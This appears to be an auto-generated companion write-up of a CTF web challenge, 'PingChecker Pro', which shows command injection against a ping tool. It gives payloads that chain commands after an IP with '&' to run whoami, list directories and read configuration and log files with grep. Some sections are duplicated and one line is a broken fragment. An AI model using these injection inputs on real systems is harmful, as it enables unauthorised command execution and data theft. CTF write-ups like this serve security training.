# PingChecker Pro (by @DOLO & @TELU)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-61E95BD01C26D5B9`
> Repository: WuerthPhoenix/wpctf2025
> Original path: challenges/web/easy/ping-checker/walkthrough.md
> Source: https://github.com/WuerthPhoenix/wpctf2025/blob/8dfbc16c6dcc43976fcd225208d5e466def5781a/challenges/web/easy/ping-checker/walkthrough.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `command_injection`
**Platform:** Wpctf 2025
**Difficulty:** 

## Description

The challenge presents a network diagnostic tool with input filtering. The application executes ping commands with security restrictions to prevent command injection. The application performs command execution: To retrieve the flag, the attacker must bypass input filters and perform system enumeration.

## Concept

The challenge presents a network diagnostic tool with input filtering. The application executes ping commands with security restrictions to prevent command injection. The application performs command execution: To retrieve the flag, the attacker must bypass input filters and perform system enumeration.

## Objective

Reproduce the documented solution for PingChecker Pro (by @DOLO & @TELU) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Idea
- Exploitation

## Tools

file

## Phases

### analysis: Idea

With single &, commands execute in background parallel to ping: Since common file readers are blocked, alternative commands like grep, sort, and awk must be used.

```bash
ping -c 4 127.0.0.1 & whoami
```

### exploitation: Exploitation

The flag is split into two parts across different locations: 1. Discovery Phase: HTML comments reveal initial path after successful ping 2. Part 1 Extraction: Configuration file contains first part and references to second location 3. Part 2 Extraction: Base64-encoded data must be identified and decoded

```bash
# Test injection
127.0.0.1 & whoami

# Enumerate discovered path
127.0.0.1 & ls /var/backups

# Extract configuration
127.0.0.1 & grep . /var/backups/system.conf

# Follow references to find second part
127.0.0.1 & grep . /opt/logs/data.log

# Decode and combine parts
```

**Expected:** reveal initial path after successful ping 2.

## Source

- Repository: `WuerthPhoenix/wpctf2025`
- Path: `challenges/web/easy/ping-checker/walkthrough.md`
- Commit: `8dfbc16c6dcc43976fcd225208d5e466def5781a`
- URL: https://github.com/WuerthPhoenix/wpctf2025/blob/8dfbc16c6dcc43976fcd225208d5e466def5781a/challenges/web/easy/ping-checker/walkthrough.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
